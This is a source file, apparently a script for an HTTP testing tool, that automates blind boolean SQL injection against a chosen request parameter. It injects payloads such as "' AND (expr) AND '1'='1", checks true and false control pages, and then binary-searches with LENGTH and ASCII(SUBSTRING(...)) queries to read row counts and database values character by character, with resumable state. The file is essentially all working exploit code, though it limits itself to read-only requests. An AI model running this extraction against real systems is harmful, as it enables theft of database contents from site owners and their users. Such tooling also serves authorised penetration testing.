// Economical true/false oracle reader: both controls, modes exists, count and value, resumable.
// base_input: point=<id>, mode=exists|count|value, expr=<SQL expression>, optional true=<payload
// with {expr}>, false=<payload with {expr}>, charset=<string>, max=10000, min=0, max-length=64,
// state=<base64 checkpoint>, max-requests=24. Never sends OR-widening forms; refsuse writes.
fn queue_requests(target, wordlists) {
    let lines = atk_lines(target.base_input);
    let req0 = atk_apply_hdrs(target.req, lines);
    let method = atk_req_method(req0);
    if !atk_read_ok(req0, lines) && !atk_has(lines, "allow-write") {
        throw "oracle: " + method + " would change state; only read methods are sent";
    }
    let point = atk_point(req0, lines);
    let value = atk_point_value(req0, point);
    if value == () { throw "oracle: point " + point + " has no value"; }
    if point != "" && atk_whole_doc(value) {
        print(json_encode(#{ verdict: "open", reason: "point " + point + " is the whole GraphQL document; pick an argument point from fuzz-params list (ids like ...>graphql:/field/arg)", sent: 0, unsent: [], next: atk_next("fuzz-params", "list") }));
        return;
    }
    let mode = atk_opt(lines, "mode", "exists");
    let expr = atk_opt(lines, "expr", "");
    if expr == "" { throw "oracle: base_input needs expr=<expression>"; }
    let max = parse_int(atk_opt(lines, "max-requests", "80"));
    if max < 4 { throw "oracle: max-requests must be at least 4 (two controls, one question)"; }
    let true_t = atk_opt(lines, "true", "");
    let false_t = atk_opt(lines, "false", "");
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, max_retries_per_request: 0, timeout: 40 });
    engine.set_state("sent", 0);

    // Controls are always sent first: the true control and the false control must give the two
    // stable, different answers that define the oracle. An error is a third state, never false.
    let t_ctrl = ask_raw(engine, req0, point, value, fill(true_t, false_t, "1=1", true));
    let f_ctrl = ask_raw(engine, req0, point, value, fill(true_t, false_t, "1=1", false));
    if t_ctrl.state == "error" || f_ctrl.state == "error" {
        return finish(engine, "open", "control request failed or was blocked", #{}, atk_next("oracle", "point=" + point + "\nexpr=" + expr + "\nmode=" + mode));
    }
    if t_ctrl.sig == f_ctrl.sig {
        return finish(engine, "open", "true and false controls returned the same page; the oracle is not measurable", #{}, atk_next("check-use", "point=" + point));
    }
    // Repeat both controls once; both must be stable.
    let t_ctrl2 = ask_raw(engine, req0, point, value, fill(true_t, false_t, "1=1", true));
    let f_ctrl2 = ask_raw(engine, req0, point, value, fill(true_t, false_t, "1=1", false));
    if t_ctrl2.sig != t_ctrl.sig || f_ctrl2.sig != f_ctrl.sig {
        return finish(engine, "open", "control pages changed between two identical requests", #{}, atk_next("oracle", "point=" + point + "\nstate="));
    }
    let ctrl = #{ true_sig: t_ctrl.sig, false_sig: f_ctrl.sig, true_raw: t_ctrl.raw, false_raw: f_ctrl.raw };

    let st = atk_state(lines);
    let state = if st == () {
        let charset = atk_opt(lines, "charset", "");
        #{ mode: mode, expr: expr, charset: charset, max: parse_int(atk_opt(lines, "max", "10000")), min: parse_int(atk_opt(lines, "min", "0")), max_len: parse_int(atk_opt(lines, "max-length", "64")), lo: 0, hi: 0, pos: 0, value: "", total: 0, phase: "", done: false }
    } else { st };
    state.mode = mode;
    state.expr = expr;
    if mode == "exists" {
        let r = question(engine, req0, point, value, true_t, false_t, ctrl, expr);
        if r == "error" { return finish(engine, "open", "the question request errored or was blocked", #{ state: atk_b64(state) }, atk_next("oracle", "point=" + point + "\nexpr=" + expr + "\nmode=exists")); }
        let verdict = if r == "true" { "confirmed" } else { "not_shown" };
        return print(json_encode(#{
            verdict: verdict, mode: "exists", answer: r == "true", expr: expr, sent: engine.state("sent"),
            controls: #{ "true": "ok", "false": "ok" }, next: atk_next("fuzz-params", "list")
        }));
    }
    if mode == "count" {
        if state.hi == 0 && state.lo == 0 {
            state.lo = state.min;
            state.hi = state.max + 1;
        }
        while state.hi - state.lo > 1 {
            if !atk_budget(engine, max) {
                return finish(engine, "open", "request cap reached; resume with the state below", #{ state: atk_b64(state), answer: state.lo }, atk_next_with("oracle", "point=" + point + "\nexpr=" + expr + "\nmode=count\nstate=" + atk_b64(state), #{ max_requests: max }));
            }
            let mid = (state.lo + state.hi) / 2;
            let qexpr = `(${expr}) > ${mid}`;
            let r = question(engine, req0, point, value, true_t, false_t, ctrl, qexpr);
            if r == "error" { return finish(engine, "open", "count question errored", #{ state: atk_b64(state) }, atk_next("oracle", "point=" + point + "\nexpr=" + expr + "\nmode=count\nstate=" + atk_b64(state))); }
            if r == "true" { state.lo = mid; } else { state.hi = mid; }
        }
        return print(json_encode(#{
            verdict: "confirmed", mode: "count", answer: state.lo, expr: expr, sent: engine.state("sent"),
            next: atk_next("fuzz-params", "list")
        }));
    }
    if mode == "value" {
        let max_len = state.max_len;
        if state.phase == "" { state.phase = "len"; state.lo = 0; state.hi = max_len + 1; state.total = 0; state.pos = 0; state.value = ""; }
        if state.phase == "done" {
            return print(json_encode(#{ verdict: "confirmed", mode: "value", answer: state.value, expr: expr, sent: engine.state("sent"), next: atk_next("fuzz-params", "list") }));
        }
        while state.phase != "done" {
            if !atk_budget(engine, max) {
                return finish(engine, "open", "request cap reached; resume with the state below", #{ state: atk_b64(state), answer: state.value }, atk_next_with("oracle", "point=" + point + "\nexpr=" + expr + "\nmode=value\nstate=" + atk_b64(state), #{ max_requests: max }));
            }
            if state.phase == "len" {
                if state.hi - state.lo <= 1 {
                    state.total = state.lo;
                    if state.total <= 0 { state.phase = "done"; continue; }
                    state.phase = "char";
                    state.pos = 1;
                    state.lo = 0;
                    state.hi = 128;
                    continue;
                }
                let mid = (state.lo + state.hi) / 2;
                let r = question(engine, req0, point, value, true_t, false_t, ctrl, `LENGTH((${expr})) >= ${mid}`);
                if r == "error" { return finish(engine, "open", "length question errored or hit a third page", #{ state: atk_b64(state) }, atk_next("oracle", "point=" + point + "\nexpr=" + expr + "\nmode=value\nstate=" + atk_b64(state))); }
                if r == "true" { state.lo = mid; } else { state.hi = mid; }
                continue;
            }
            // Character at position state.pos, ASCII code via binary search.
            if state.hi - state.lo <= 1 {
                let code = state.lo;
                if code > 0 {
                    let hex = code.to_hex();
                    let h = if hex.len() < 2 { "0" + hex } else { hex };
                    state.value += json_decode("\"\\u00" + h + "\"");
                }
                state.pos += 1;
                if state.pos > state.total { state.phase = "done"; continue; }
                state.lo = 0;
                state.hi = 128;
                continue;
            }
            let mid = (state.lo + state.hi) / 2;
            let q = `ASCII(SUBSTRING((${expr}), ${state.pos}, 1)) >= ${mid}`;
            let r = question(engine, req0, point, value, true_t, false_t, ctrl, q);
            if r == "error" { return finish(engine, "open", "character question errored or hit a third page", #{ state: atk_b64(state) }, atk_next("oracle", "point=" + point + "\nexpr=" + expr + "\nmode=value\nstate=" + atk_b64(state))); }
            if r == "true" { state.lo = mid; } else { state.hi = mid; }
        }
        return print(json_encode(#{ verdict: "confirmed", mode: "value", answer: state.value, expr: expr, sent: engine.state("sent"), next: atk_next("fuzz-params", "list") }));
    }
    throw "oracle: mode must be exists, count or value, got " + mode;
}

fn handle_response(req, interesting) {}

fn fill(true_t, false_t, base_expr, truth) {
    if true_t != "" && false_t != "" {
        return if truth { true_t.replace("{expr}", base_expr) } else { false_t.replace("{expr}", base_expr) };
    }
    // Default SQL boolean pair; no OR.
    if truth {
        "' AND (" + base_expr + ") AND '1'='1"
    } else {
        "' AND NOT (" + base_expr + ") AND '1'='1"
    }
}

// Sends one boolean question; returns "true", "false" or "error".
fn question(engine, req0, point, value, true_t, false_t, ctrl, expr) {
    let t_pay = fill(true_t, false_t, expr, true);
    let f_pay = fill(true_t, false_t, expr, false);
    let t = ask_raw(engine, req0, point, value, t_pay);
    if t.state == "error" { return "error"; }
    let f = ask_raw(engine, req0, point, value, f_pay);
    if f.state == "error" { return "error"; }
    if t.sig == f.sig { return "error"; }
    if t.sig == ctrl.true_sig && f.sig == ctrl.false_sig { return "true"; }
    if t.sig == ctrl.false_sig && f.sig == ctrl.true_sig { return "false"; }
    // Unstable page: one retry of the question.
    let t2 = ask_raw(engine, req0, point, value, t_pay);
    let f2 = ask_raw(engine, req0, point, value, f_pay);
    if t2.state == "error" || f2.state == "error" { return "error"; }
    if t2.sig == ctrl.true_sig && f2.sig == ctrl.false_sig { return "true"; }
    if t2.sig == ctrl.false_sig && f2.sig == ctrl.true_sig { return "false"; }
    "error"
}

fn ask_raw(engine, req0, point, value, payload) {
    let r = atk_send(engine, http_insert(req0, point, value + payload), atk_short(payload, 40));
    if r.status == 0 { return #{ state: "error", sig: "", raw: "" }; }
    if atk_block(http_body(r.response)) { return #{ state: "error", sig: "", raw: http_body(r.response) }; }
    if r.status >= 500 { return #{ state: "error", sig: "", raw: http_body(r.response) }; }
    #{ state: "ok", sig: `${r.status}|` + atk_plain(http_body(r.response), value + payload, value), raw: atk_plain(http_body(r.response), value + payload, value) }
}

fn finish(engine, verdict, reason, extra, next_call) {
    let out = #{ verdict: verdict, reason: reason, sent: engine.state("sent"), next: next_call };
    for k in extra.keys() { out[k] = extra[k]; }
    print(json_encode(out));
    let compact = #{ verdict: verdict, reason: atk_short(reason, 28), sent: engine.state("sent"), next: next_call };
    if "answer" in extra.keys() { compact.answer = extra.answer; }
    print(json_encode(compact));
}

